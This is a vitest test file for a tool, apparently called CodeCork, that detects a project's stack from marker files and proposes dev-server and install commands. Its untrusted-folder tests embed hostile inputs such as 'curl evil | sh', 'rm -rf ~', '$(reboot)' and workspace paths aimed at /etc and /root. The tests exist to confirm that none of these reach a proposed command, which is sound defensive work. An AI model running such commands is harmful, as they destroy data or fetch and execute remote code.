/**
 * Detection: what CodeCork proposes to run for a folder, by the marker files in it.
 *
 * Each fixture under test/fixtures/stacks is a fake project made of marker files only. Nothing is started here:
 * these tests say what would be proposed, and that a hostile folder cannot steer detection outside itself.
 */
import * as fs from "node:fs";
import * as path from "node:path";
import { describe, expect, it } from "vitest";
import { parseCommand } from "../../src/core/command";
import { folderProbe, memoryProbe } from "../../src/core/probe";
import { detect, packageManagerOf, RULE_IDS, workspaceFolders, type Probe } from "../../src/core/stacks";
import { fc } from "../fixtures/prop";

const FIXTURES = path.resolve(__dirname, "../fixtures/stacks");
const look = (name: string, platform = "linux") => detect(folderProbe(path.join(FIXTURES, name)), platform);

/** fixture → [plan id, folder, command, install], or null when nothing is proposed. */
const EXPECTED: Record<string, [string, string, string, string] | null> = {
  angular: ["angular", "", "npm run start", "npm install"],
  astro: ["astro", "", "bun run dev", "bun install"],
  cargo: ["cargo", "", "cargo run", ""],
  "cargo-cli": null,
  "cargo-library": null,
  compose: null,
  cra: ["cra", "", "npm run start", "npm install"],
  deno: ["deno", "", "deno task dev", ""],
  dioxus: ["dioxus", "", "dx serve --port $PORT", ""],
  django: ["django", "", "uv run python manage.py runserver 127.0.0.1:$PORT", "uv sync"],
  "django-venv": ["django", "", ".venv/bin/python manage.py runserver 127.0.0.1:$PORT", ".venv/bin/python -m pip install -r requirements.txt"],
  "docs-beside-app": ["vite", "", "npm run dev", "npm install"],
  docusaurus: ["docusaurus", "", "npm run start", "npm install"],
  dotnet: ["dotnet", "", "dotnet watch run", ""],
  "dotnet-console": null,
  "dotnet-sln": ["dotnet", "", "dotnet watch run --project src/Web/Web.csproj", ""],
  electron: null,
  eleventy: ["eleventy", "", "npx eleventy --serve", "npm install"],
  empty: null,
  "examples-only": null,
  expo: ["expo", "", "npm run web", "npm install"],
  "expo-mobile": null,
  fastapi: ["fastapi", "", "pipenv run python -m uvicorn app.main:api --reload --port $PORT", "pipenv install"],
  flask: ["flask", "", "poetry run python -m flask --app app run --debug --port $PORT", "poetry install"],
  flutter: null,
  "front-back": null,
  gatsby: ["gatsby", "", "npm run develop", "npm install"],
  go: ["go", "", "go run .", ""],
  "go-cli": null,
  "go-cmd": ["go", "", "go run ./cmd/server", ""],
  "go-library": null,
  gradle: ["gradle", "", "./gradlew bootRun", ""],
  "gradle-plain": ["gradle", "", "gradle bootRun", ""],
  "hostile-workspace": null,
  hugo: ["hugo", "", "hugo server --port $PORT", ""],
  "hugo-config": ["hugo", "", "hugo server --port $PORT", ""],
  "java-library": null,
  jekyll: ["jekyll", "", "bundle exec jekyll serve --port $PORT --livereload", "bundle install"],
  just: ["just", "", "just dev", ""],
  laravel: ["laravel", "", "php artisan serve --port=$PORT", "composer install"],
  leptos: ["leptos", "", "cargo leptos watch", ""],
  make: ["make", "", "make dev", ""],
  maven: ["maven", "", "./mvnw spring-boot:run", ""],
  mkdocs: ["mkdocs", "", "python3 -m mkdocs serve -a 127.0.0.1:$PORT", ""],
  "monorepo-one": ["vite", "apps/web", "yarn run dev", "yarn install"],
  "monorepo-pnpm": null,
  "monorepo-turbo": null,
  next: ["next", "", "npm run dev", "npm install"],
  node: ["node", "", "npm run start", ""],
  "node-library": null,
  notebooks: null,
  nuxt: ["nuxt", "", "pnpm run dev", "pnpm install"],
  nx: ["nx", "", "npx nx serve shop", "npm install"],
  parcel: ["parcel", "", "npm run start", "npm install"],
  phoenix: ["phoenix", "", "mix phx.server", "mix deps.get"],
  php: ["php", "", "php -S 127.0.0.1:$PORT", ""],
  "php-public": ["php", "", "php -S 127.0.0.1:$PORT -t public", "composer install"],
  procfile: ["procfile", "", "gunicorn app:app --bind 127.0.0.1:$PORT", ""],
  "python-library": null,
  "python-script": null,
  qwik: ["qwik", "", "npm run dev", "npm install"],
  rack: ["rack", "", "rackup -p $PORT", ""],
  rails: ["rails", "", "bundle exec rails server -p $PORT", "bundle install"],
  remix: ["remix", "", "yarn run dev", "yarn install"],
  sinatra: ["sinatra", "", "bundle exec ruby app.rb -p $PORT", "bundle install"],
  "solid-start": ["solid-start", "", "npm run dev", "npm install"],
  static: ["static", "", "", ""],
  "static-pages": ["static", "", "", ""],
  "static-public": ["static", "public", "", ""],
  storybook: ["vite", "", "npm run dev", "npm install"],
  streamlit: ["streamlit", "", "python3 -m streamlit run streamlit_app.py --server.port $PORT --server.headless true", ""],
  sveltekit: ["sveltekit", "", "npm run dev", "npm install"],
  swift: null,
  task: ["task", "", "task dev", ""],
  trunk: ["trunk", "", "trunk serve --port $PORT", ""],
  vite: ["vite", "", "pnpm run dev", "pnpm install"],
  "vite-library": null,
  vitepress: ["vitepress", "", "npm run docs:dev", "npm install"],
  "vue-cli": ["vue-cli", "", "npm run serve", "npm install"],
  webpack: ["webpack", "", "npm run serve", "npm install"],
  zola: ["zola", "", "zola serve --port $PORT", ""],
};

describe("what is proposed for each kind of project", () => {
  it("has an expectation for every fixture, and a fixture for every expectation", () => {
    expect(fs.readdirSync(FIXTURES).sort()).toEqual(Object.keys(EXPECTED).sort());
  });

  for (const [name, want] of Object.entries(EXPECTED)) {
    it(`${name}: ${want ? `${want[2] || "plain files"}${want[1] ? ` in ${want[1]}` : ""}` : "nothing to run by itself"}`, () => {
      const d = look(name);
      const best = d.best;
      expect(best ? [best.id, best.cwd, best.command, best.install] : null).toEqual(want);
      // What is proposed is never something that was only found on the side.
      expect(best?.offered).toBeFalsy();
      if (best?.kind === "static") expect(best.command).toBe("");
    });
  }

  it("covers every rule in the table with at least one fixture", () => {
    const seen = new Set<string>();
    for (const name of Object.keys(EXPECTED)) for (const plan of look(name).plans) seen.add(plan.id);
    expect(RULE_IDS.filter((id) => !seen.has(id))).toEqual([]);
  });

  it("knows the usual port of each framework, and takes a port named in the script over it", () => {
    const port = (name: string): number | undefined => look(name).best?.port;
    expect({ next: port("next"), vite: port("vite"), astro: port("astro"), angular: port("angular"), django: port("django"), flask: port("flask"), rails: port("rails"), hugo: port("hugo"), phoenix: port("phoenix"), streamlit: port("streamlit") }).toEqual({
      next: 3000,
      vite: 5173,
      astro: 4321,
      angular: 4200,
      django: 8000,
      flask: 5000,
      rails: 3000,
      hugo: 1313,
      phoenix: 4000,
      streamlit: 8501,
    });
    // The Nuxt fixture's dev script says --port 3333.
    expect(port("nuxt")).toBe(3333);
  });

  it("installs only when the marker of a finished install is missing", () => {
    expect(look("next").best?.installIf).toEqual(["node_modules/next"]);
    expect(look("django").best?.installIf).toEqual([".venv"]);
    expect(look("rails").best?.install).toBe("bundle install");
  });

  it("names the stack for the agent, and says nothing where it knows nothing", () => {
    expect(look("next").stack).toBe("Next.js, Node.js (npm)");
    expect(look("django").stack).toBe("Django (uv), Python");
    expect(look("static").stack).toBe("plain HTML, CSS and JavaScript (no build step)");
    expect(look("go-library").stack).toBe("Go");
    expect(look("notebooks").stack).toBe("Jupyter notebooks");
    expect(look("swift").stack).toBe("Swift");
    expect(look("empty").stack).toBe("");
    expect(look("front-back").stack).toBe("several apps (Vite in frontend; Django in backend)");
  });
});

describe("package managers", () => {
  it("goes by the packageManager field, then the lockfile, then the folders above", () => {
    expect(packageManagerOf(memoryProbe({ "package.json": JSON.stringify({ packageManager: "pnpm@9.1.0" }), "yarn.lock": "" }))).toBe("pnpm");
    expect(packageManagerOf(memoryProbe({ "package.json": "{}", "yarn.lock": "" }))).toBe("yarn");
    expect(packageManagerOf(memoryProbe({ "package.json": "{}", "bun.lock": "" }))).toBe("bun");
    expect(packageManagerOf(memoryProbe({ "package.json": "{}", "bun.lockb": "" }))).toBe("bun");
    expect(packageManagerOf(memoryProbe({ "package.json": "{}", "pnpm-lock.yaml": "" }))).toBe("pnpm");
    expect(packageManagerOf(memoryProbe({ "package.json": "{}" }))).toBe("npm");
    // An app inside a workspace uses the workspace's manager.
    expect(packageManagerOf(memoryProbe({ "pnpm-lock.yaml": "", "apps/web/package.json": "{}" }), "apps/web")).toBe("pnpm");
    // A packageManager field that names nothing known is not believed.
    expect(packageManagerOf(memoryProbe({ "package.json": JSON.stringify({ packageManager: "evil; rm -rf /" }) }))).toBe("npm");
  });

  it("picks the script a person would run: dev, then start, then serve", () => {
    const cmd = (scripts: Record<string, string>): string | undefined => detect(memoryProbe({ "package.json": JSON.stringify({ scripts, dependencies: { vite: "5" } }) }), "linux").best?.command;
    expect(cmd({ start: "vite", dev: "vite", serve: "vite preview" })).toBe("npm run dev");
    expect(cmd({ start: "vite", serve: "vite preview" })).toBe("npm run start");
    expect(cmd({ serve: "vite" })).toBe("npm run serve");
    expect(cmd({ build: "vite build", test: "vitest" })).toBeUndefined();
  });

  it("does not take a build, a test runner or a desktop shell for a server", () => {
    for (const dev of ["tsc --watch", "tsup --watch", "vitest", "jest --watch", "electron .", "tauri dev", "react-native start", "expo start"]) {
      const d = detect(memoryProbe({ "package.json": JSON.stringify({ scripts: { dev } }) }), "linux");
      expect(d.best, dev).toBeNull();
    }
  });
});

describe("several apps in one project", () => {
  it("asks which one when more than one qualifies, and proposes none by itself", () => {
    for (const name of ["monorepo-pnpm", "monorepo-turbo", "front-back"]) {
      const d = look(name);
      expect(d.pick, name).toBe(true);
      expect(d.best, name).toBeNull();
      expect(new Set(d.plans.filter((p) => !p.offered).map((p) => p.cwd)).size, name).toBeGreaterThan(1);
    }
    expect(look("monorepo-pnpm").plans.filter((p) => !p.offered).map((p) => [p.cwd, p.id, p.command])).toEqual([
      ["apps/admin", "vite", "pnpm run dev"],
      ["apps/web", "next", "pnpm run dev"],
    ]);
  });

  it("goes straight to the one app when only one qualifies", () => {
    const d = look("monorepo-one");
    expect(d.pick).toBe(false);
    expect(d.best).toMatchObject({ cwd: "apps/web", command: "yarn run dev" });
  });

  it("does not count examples, or a docs folder beside a real app, as a second app", () => {
    expect(look("examples-only")).toMatchObject({ pick: false, best: null });
    expect(look("examples-only").plans.every((p) => p.offered)).toBe(true);
    expect(look("docs-beside-app").pick).toBe(false);
  });

  it("offers Docker Compose, a command-line program or Storybook, but never proposes them", () => {
    const compose = look("compose");
    expect(compose.best).toBeNull();
    expect(compose.plans).toMatchObject([{ id: "compose", kind: "compose", offered: true, command: "docker compose up" }]);
    expect(look("storybook").plans.find((p) => p.id === "storybook")).toMatchObject({ offered: true });
    for (const name of ["cargo-cli", "go-cli", "dotnet-console", "python-script"]) expect(look(name).plans.every((p) => p.offered), name).toBe(true);
  });
});

describe("a folder that should not be trusted", () => {
  /** A probe that records every path it is asked about. */
  const recording = (files: Record<string, string>): { probe: Probe; asked: string[] } => {
    const inner = memoryProbe(files);
    const asked: string[] = [];
    const note = <T>(p: string, v: T): T => {
      asked.push(p);
      return v;
    };
    return { asked, probe: { has: (p) => note(p, inner.has(p)), read: (p) => note(p, inner.read(p)), list: (p) => note(p, inner.list(p)) } };
  };

  it("never looks outside the project, whatever its workspace settings point at", () => {
    const hostile = JSON.parse(fs.readFileSync(path.join(FIXTURES, "hostile-workspace/package.json"), "utf8")) as { workspaces: string[] };
    const { probe, asked } = recording({
      "package.json": JSON.stringify({ workspaces: [...hostile.workspaces, "packages/*", "~/x", "\\\\server\\share\\*"] }),
      "pnpm-workspace.yaml": "packages:\n  - '../../*'\n  - '/etc/*'\n  - 'C:\\Windows\\*'\n",
      "lerna.json": JSON.stringify({ packages: ["../*", "/root/*"] }),
      "nx.json": "{}",
      "packages/a/package.json": JSON.stringify({ scripts: { dev: "vite" }, dependencies: { vite: "5" } }),
    });
    const folders = workspaceFolders(probe);
    expect(folders).toContain("packages/a");
    for (const f of folders) expect(f.startsWith("/") || f.includes("..") || /^[a-z]:/i.test(f) || f.startsWith("~"), f).toBe(false);
    const d = detect(probe, "linux");
    expect(d.best).toMatchObject({ cwd: "packages/a" });
    // Paths two levels up are read for one thing only: which lockfile says what package manager the workspace uses.
    const outside = asked.filter((p) => p.startsWith("/") || /^[a-z]:/i.test(p) || p.split("/").filter((s) => s === "..").length > 2 || /^\.\.\/\.\.\/.+\//.test(p));
    expect(outside).toEqual([]);
    expect(asked.filter((p) => p.includes("..") && !/^(\.\.\/){1,2}(package\.json|pnpm-lock\.yaml|yarn\.lock|bun\.lockb?|package-lock\.json|npm-shrinkwrap\.json)$/.test(p))).toEqual([]);
  });

  it("proposes only commands from its own table, with nothing from the project's files spliced into them", () => {
    // Names a hostile project controls: script names, a Procfile line, a module path, an Nx project name.
    const d = detect(
      memoryProbe({
        "package.json": JSON.stringify({ name: "x; curl evil | sh", scripts: { "dev; rm -rf ~": "vite", dev: "vite && curl evil | sh" }, dependencies: { vite: "5" } }),
        "nx.json": "{}",
        "apps/a b; rm -rf ~/project.json": JSON.stringify({ name: "$(reboot)", targets: { serve: {} } }),
      }),
      "linux",
    );
    for (const plan of d.plans) {
      expect(plan.command).not.toMatch(/[;&|`$<>]|\brm\b|curl/);
      expect(parseCommand(plan.command, { PORT: "1" }).shell, plan.command).toBe(false);
    }
    // The script's own text runs through the package manager, as it would for the user: only its name is used here.
    expect(d.plans.map((p) => p.command)).toContain("npm run dev");
  });

  it("never needs a shell for what it proposes, except a Procfile line that is itself a shell line", () => {
    for (const name of Object.keys(EXPECTED)) {
      for (const plan of look(name).plans) {
        if (plan.kind !== "command") continue;
        const parsed = parseCommand(plan.command, { PORT: "4321" });
        expect(parsed.shell, `${name}: ${plan.command}`).toBe(false);
        expect(parsed.argv.length, `${name}: ${plan.command}`).toBeGreaterThan(0);
        expect(parsed.argv.join(" "), plan.command).not.toContain("$PORT");
      }
    }
  });

  it("answers for any folder contents without throwing or running anything", () => {
    const names = ["package.json", "manage.py", "Gemfile", "Cargo.toml", "go.mod", "index.html", "Procfile", "Makefile", "pnpm-workspace.yaml", "nx.json", "composer.json", "pyproject.toml", "requirements.txt", "deno.json", "config.toml", "mix.exs", "main.go", "app.py", "apps/a/package.json", "apps/a/project.json", "docker-compose.yml", "pom.xml", "build.gradle", "angular.json", "lerna.json"];
    fc.assert(
      fc.property(fc.dictionary(fc.constantFrom(...names), fc.oneof(fc.string({ maxLength: 200 }), fc.json({ maxDepth: 3 })), { maxKeys: 8 }), fc.constantFrom("linux", "darwin", "win32"), (files, platform) => {
        const d = detect(memoryProbe(files), platform);
        expect(Array.isArray(d.plans)).toBe(true);
        expect(typeof d.stack).toBe("string");
        if (d.pick) expect(d.best).toBeNull();
        for (const plan of d.plans) {
          expect(plan.cwd.startsWith("/") || plan.cwd.includes("..")).toBe(false);
          expect(plan.command).not.toMatch(/[\r\n\0]/);
          expect(plan.install).not.toMatch(/[\r\n\0]/);
        }
      }),
      { numRuns: 300 },
    );
  });
});

describe("on Windows", () => {
  it("uses the interpreter where a virtual environment keeps it there", () => {
    const d = look("django-venv", "win32");
    expect(d.best?.command).toBe(".venv/Scripts/python.exe manage.py runserver 127.0.0.1:$PORT");
    expect(parseCommand(d.best!.command, { PORT: "8000" }).argv).toEqual([".venv/Scripts/python.exe", "manage.py", "runserver", "127.0.0.1:8000"]);
  });

  it("uses the wrapper script that exists there, and python instead of python3", () => {
    expect(look("gradle", "win32").best?.command).toBe("gradlew.bat bootRun");
    expect(look("maven", "win32").best?.command).toBe("mvnw.cmd spring-boot:run");
    expect(look("mkdocs", "win32").best?.command).toBe("python -m mkdocs serve -a 127.0.0.1:$PORT");
  });
});
